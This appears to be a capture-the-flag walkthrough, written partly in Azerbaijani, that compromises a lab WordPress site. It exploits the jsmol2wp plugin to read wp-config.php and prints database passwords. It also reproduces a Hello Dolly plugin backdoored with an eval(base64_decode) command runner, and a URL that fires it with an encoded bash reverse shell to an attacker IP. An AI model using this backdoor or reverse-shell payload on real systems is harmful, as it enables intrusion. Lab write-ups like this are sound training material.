<img width="1402" height="687" alt="image" src="https://github.com/user-attachments/assets/8e3aa923-072f-4443-94d1-d591e59bb0c1" />
		http://IP getdim ve http://www.smol.thm/ yonlendirib server(?dns) xetasi verdi
		men de /etc/hosts a elave etdim


<img width="1467" height="707" alt="image" src="https://github.com/user-attachments/assets/4c60b1a1-8b9d-4d6e-afc4-8dabac9eb005" />

		wpscan --url http://www.smol.thm/ -e vp,u --plugins-detection aggressive --api-token YOUR_TOKEN
		This gives the users admin, gege, diego, wp, and think, and flags the vulnerable jsmol2wp plugin.

	<img width="1012" height="505" alt="image" src="https://github.com/user-attachments/assets/8103f461-7955-4d2e-87bf-ed394ab11ba8" />

<img width="762" height="502" alt="image" src="https://github.com/user-attachments/assets/159f47d8-38cd-4c46-9795-8f8b6ed410f9" />

<img width="730" height="115" alt="image" src="https://github.com/user-attachments/assets/2f7b2de6-fb92-46dc-b3f8-e4d93949d164" />
<img width="957" height="663" alt="image" src="https://github.com/user-attachments/assets/0850938d-cff2-4d73-9caf-869993504918" />
<img width="950" height="308" alt="image" src="https://github.com/user-attachments/assets/0e6d524b-097e-41ff-80dd-c0dc1fef7469" />
<img width="1901" height="865" alt="image" src="https://github.com/user-attachments/assets/3d1e5d36-3db7-4407-8e6e-0e83a224f8a1" />
cve sini tapdim. https://github.com/sullo/advisory-archives/blob/master/wordpress-jsmol2wp-CVE-2018-20463-CVE-2018-20462.txt

<img width="1637" height="839" alt="image" src="https://github.com/user-attachments/assets/9b10a169-686c-4f53-8e86-705f6b968cd5" />
define( 'DB_NAME', 'wordpress' );

/** Database username */
define( 'DB_USER', 'wpuser' );

/** Database password */
define( 'DB_PASSWORD', 'kbLSF2Vop#lw3rjDZ629*Z%G' );

/** Database hostname */
define( 'DB_HOST', 'localhost' );

/** Database charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8' );

/** The database collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );

localhost oldugu ucun
<img width="838" height="617" alt="image" src="https://github.com/user-attachments/assets/336805e9-968d-4e64-8964-5af4403f1343" />

<img width="1034" height="448" alt="image" src="https://github.com/user-attachments/assets/123e9d01-01a3-4171-91fd-ab82d61f2658" />


<?php
/**
 * @package Hello_Dolly
 * @version 1.7.2
 */
/*
Plugin Name: Hello Dolly
Plugin URI: http://wordpress.org/plugins/hello-dolly/
Description: This is not just a plugin, it symbolizes the hope and enthusiasm of an entire generation summed up in two words sung most famously by Louis Armstrong: Hello, Dolly. When activated you will randomly see a lyric from <cite>Hello, Dolly</cite> in the upper right of your admin screen on every page.
Author: Matt Mullenweg
Version: 1.7.2
Author URI: http://ma.tt/
*/

function hello_dolly_get_lyric() {
	/** These are the lyrics to Hello Dolly */
	$lyrics = "Hello, Dolly
Well, hello, Dolly
It's so nice to have you back where you belong
You're lookin' swell, Dolly
I can tell, Dolly
You're still glowin', you're still crowin'
You're still goin' strong
I feel the room swayin'
While the band's playin'
One of our old favorite songs from way back when
So, take her wrap, fellas
Dolly, never go away again
Hello, Dolly
Well, hello, Dolly
It's so nice to have you back where you belong
You're lookin' swell, Dolly
I can tell, Dolly
You're still glowin', you're still crowin'
You're still goin' strong
I feel the room swayin'
While the band's playin'
One of our old favorite songs from way back when
So, golly, gee, fellas
Have a little faith in me, fellas
Dolly, never go away
Promise, you'll never go away
Dolly'll never go away again";

	// Here we split it into lines.
	$lyrics = explode( "\n", $lyrics );

	// And then randomly choose a line.
	return wptexturize( $lyrics[ mt_rand( 0, count( $lyrics ) - 1 ) ] );
}

// This just echoes the chosen line, we'll position it later.
function hello_dolly() {
	eval(base64_decode('CiBpZiAoaXNzZXQoJF9HRVRbIlwxNDNcMTU1XHg2NCJdKSkgeyBzeXN0ZW0oJF9HRVRbIlwxNDNceDZkXDE0NCJdKTsgfSA='));
	
	$chosen = hello_dolly_get_lyric();
	$lang   = '';
	if ( 'en_' !== substr( get_user_locale(), 0, 3 ) ) {
		$lang = ' lang="en"';
	}

	printf(
		'<p id="dolly"><span class="screen-reader-text">%s </span><span dir="ltr"%s>%s</span></p>',
		__( 'Quote from Hello Dolly song, by Jerry Herman:' ),
		$lang,
		$chosen
	);
}

    *bu kodda backdoor scripti var  eval(base64_decode(if (isset($_GET["\143\155\x64"])) { system($_GET["\143\x6d\144"]); }));* 

// Now we set that function up to execute when the admin_notices action is called.
add_action( 'admin_notices', 'hello_dolly' );

// We need some CSS to position the paragraph.
function dolly_css() {
	echo "
	<style type='text/css'>
	#dolly {
		float: right;
		padding: 5px 10px;
		margin: 0;
		font-size: 12px;
		line-height: 1.6666;
	}
	.rtl #dolly {
		float: left;
	}
	.block-editor-page #dolly {
		display: none;
	}
	@media screen and (max-width: 782px) {
		#dolly,
		.rtl #dolly {
			float: none;
			padding-left: 0;
			padding-right: 0;
		}
	}
	</style>
	";
}

add_action( 'admin_head', 'dolly_css' );










<img width="1363" height="167" alt="image" src="https://github.com/user-attachments/assets/2a6c9cbc-b56c-494f-8f58-84fbbfa05f6d" />

http://www.smol.thm/wp-admin/index.php?cmd=echo%20YmFzaCAtaSA%2BJiAvZGV2L3RjcC8xOTIuMTY4LjEyOS4xMjUvNDQ0NCAwPiYx|base64%20-d|bash
*bash goturduk*

<img width="668" height="121" alt="image" src="https://github.com/user-attachments/assets/f5621810-b30e-4cfe-8afc-23e56e8c08ec" />

cat wp-login.php
eleyib baxdim nothing useful


zdes
<img width="642" height="596" alt="image" src="https://github.com/user-attachments/assets/83e279a4-0064-4bd3-ac19-5e97c1cf4e56" />


<img width="678" height="533" alt="image" src="https://github.com/user-attachments/assets/d6ac6fbe-b9e9-4524-9321-3e9455b43378" />


<img width="843" height="288" alt="image" src="https://github.com/user-attachments/assets/c87fa6be-0b90-4625-ac1e-8d9a116aea75" />



cmd=echo%20YmFzaCAtaSA%2BJiAvZGV2L3RjcC8xOTIuMTY4LjEyOS4xMjUvNDQ0NCAwPiYx%7Cbase64%20-d%7Cbash
	bu cmd ile bash goturdum ozumde


<img width="1087" height="777" alt="image" src="https://github.com/user-attachments/assets/eae8db67-b7e3-44d8-baa0-9f98e2aabefb" />

<img width="687" height="87" alt="image" src="https://github.com/user-attachments/assets/91a8e2bb-4f95-4b11-bf8a-b62360f44a54" />


<img width="732" height="162" alt="image" src="https://github.com/user-attachments/assets/346dc80f-4cc3-4e00-8c30-aa9d0c9c06b3" />


<img width="977" height="107" alt="image" src="https://github.com/user-attachments/assets/a9be5072-e0b6-45f1-aa02-74be892f9fa8" />

gege@ip-10-81-148-194:~$ grep -E "DB_USER|DB_PASSWORD|DB_NAME|DB_HOST" ./wp_extracted/wordpress.old/wp-config.php
define( 'DB_NAME', 'wordpress' );
define( 'DB_USER', 'xavi' );
define( 'DB_PASSWORD', 'P@ssw0rdxavi@' );
define( 'DB_HOST', 'localhost' );


<img width="992" height="311" alt="image" src="https://github.com/user-attachments/assets/eac35496-d020-4fab-a0c5-9521a89620c3" />

xavini tapdiq


<img width="800" height="130" alt="image" src="https://github.com/user-attachments/assets/30f6fd3f-f96c-440b-a3e8-6cd867573fec" />


<img width="425" height="38" alt="image" src="https://github.com/user-attachments/assets/cf618dff-9b2a-40b4-ac1a-ecd5da98c814" />
